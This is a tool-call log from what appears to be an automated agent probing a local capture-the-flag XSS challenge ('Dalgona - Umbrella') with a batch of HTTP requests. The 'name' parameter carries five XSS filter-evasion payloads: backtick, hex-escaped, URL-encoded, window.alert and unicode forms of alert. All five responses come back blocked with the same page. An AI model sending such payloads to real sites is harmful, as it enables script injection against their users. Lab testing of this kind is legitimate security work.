# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Call ID**: 3EU9Ut9LlPFGr3ZjD0jQLqEnGn6

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32846
concurrent: 5
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page
    /page
    /page
    /page
    /page
query-params: |-
    name=alert`XSS`
    name=alert\x28\x27XSS\x27\x29
    name=alert%28%27XSS%27%29
    name=window.alert`XSS`
    name=alert(\u0027XSS\u0027)
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page -> Status: 200, Size: 817 bytes
[info] [5/5] /page -> Status: 200, Size: 817 bytes
[info] [3/5] /page -> Status: 200, Size: 817 bytes
[info] [2/5] /page -> Status: 200, Size: 817 bytes
[info] [4/5] /page -> Status: 200, Size: 817 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3876801110.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 10:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss30.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'S'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." value="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page                                              200      817       
[info] 5      /page                                              200      817       
[info] 3      /page                                              200      817       
[info] 2      /page                                              200      817       
[info] 4      /page                                              200      817       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
